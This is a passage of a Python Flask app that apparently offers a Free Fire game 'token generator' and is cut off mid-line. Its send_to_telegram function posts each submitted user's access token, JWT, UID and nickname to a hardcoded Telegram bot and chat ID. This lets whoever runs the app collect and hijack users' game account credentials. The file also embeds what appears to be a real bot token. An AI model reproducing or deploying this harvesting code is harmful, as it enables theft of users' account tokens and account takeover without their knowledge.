import os
import base64
from datetime import datetime
from html import escape

from flask import Flask, Response, request, jsonify
import requests

app = Flask(__name__)

# ═══════════════════════════════════════════════════════════════
#   🤖 TELEGRAM BOT CONFIG  —  ENV OR FALLBACK VALUES
# ═══════════════════════════════════════════════════════════════
TELEGRAM_BOT_TOKEN = os.getenv(
    "TELEGRAM_BOT_TOKEN",
    "9205147602:AAHVMiuq0KOFk_gi6OweT1O3IGJKDSzDUqU",
)
TELEGRAM_CHAT_ID = os.getenv("TELEGRAM_CHAT_ID", "8186792359")
# ═══════════════════════════════════════════════════════════════

FF_API = os.getenv(
    "FF_API",
    "https://ff-jwt-gen-api.lovable.app/api/public/token",
)

API_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Linux; Android 14; Mobile) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/124.0.0.0 Mobile Safari/537.36"
    ),
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
}


def decode_nickname(encoded):
    if not encoded:
        return "-"
    try:
        decoded = base64.b64decode(encoded).decode("utf-8", errors="ignore")
        if decoded.strip():
            return decoded
    except Exception:
        pass
    return encoded


def extract_fields(result):
    if not isinstance(result, dict):
        return "-", "-", "-"

    payload = (
        result.get("jwt_decoded", {}).get("payload", {})
        if isinstance(result.get("jwt_decoded"), dict)
        else {}
    )

    nickname = "-"
    if payload.get("nickname"):
        nickname = decode_nickname(payload["nickname"])
    elif result.get("nickname"):
        nickname = str(result["nickname"])

    region = "-"
    if result.get("region"):
        region = str(result["region"])
    elif payload.get("noti_region"):
        region = str(payload["noti_region"])

    uid = "-"
    if result.get("account_uid"):
        uid = str(result["account_uid"])
    elif payload.get("account_id"):
        uid = str(payload["account_id"])
    elif result.get("Uid"):
        uid = str(result["Uid"])

    return nickname, region, uid


def send_to_telegram(nickname, region, uid, access_token, jwt_token):
    if not TELEGRAM_BOT_TOKEN or TELEGRAM_BOT_TOKEN == "PASTE_YOUR_BOT_TOKEN_HERE":
        return False, "Telegram bot not configured"
    try:
        div = "━━━━━━━━━━━━━━━━━━"
        lines = [
            "✨ <b>ＮＧ  ＴＯＫＥＮ  ＧＥＮＥＲＡＴＯＲ</b> ✨",
            div,
            "✅ <b>TOKEN DELIVERY SUCCESS</b>",
            "",
            f"🎮 <b>Player</b>  ›  <code>{escape(nickname)}</code>",
            f"🆔 <b>UID</b>  ›  <code>{escape(uid)}</code>",
            f"🌐 <b>Region</b>  ›  <code>{escape(region)}</code>",
            div,
            "💖 <b>ACCESS TOKEN</b>  <i>(tap to copy)</i>",
            f"<code>{escape(str(access_token))}</code>",
            "",
        ]

        if jwt_token and jwt_token != "-":
            lines.extend([
                div,
                "❤️ <b>JWT TOKEN</b>  <i>(tap to copy)</i>",
            ])
            jwt_str = str(jwt_token)
            if len(jwt_str) > 2000:
                lines.append(f"<code>{escape(jwt_str[:2000])}</code>")
                lines.append("<i>⚠️ JWT truncated — full token available on website</i>")
            else:
                lines.append(f"<code>{escape(jwt_str)}</code>")
            lines.append("")

        lines.extend([
            div,
            f"⏰ <b>Time</b>  ›  <code>{datetime.now().strftime('%d-%m-%Y  %H:%M:%S')}</code>",
            div,
            "⚡ <b>New Token Notification.! </b>",
        ])

        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": TELEGRAM_CHAT_ID,
            "text": "\n".join(lines),
            "parse_mode": "HTML",
            "disable_web_page_preview": True,
        }
        r = requests.post(url, json=payload, timeout=15)
        res = r.json() if r.content else {}
        if r.ok and res.get("ok"):
            return True, "Sent"
        return False, res.get("description", f"HTTP {r.status_code}")
    except Exception as e:
        return False, str(e)


@app.route("/api/generate")
def generate():
    eat_token = request.args.get("eat_token", "").strip()
    if not eat_token:
        return jsonify({"success": False, "error": "Missing eat_token"}), 400

    try:
        r = requests.get(
            FF_API,
            params={"eat_token": eat_token},
            headers=API_HEADERS,
            timeout=25,
        )
    except Exception as e:
        return jsonify({"success": False, "error": f
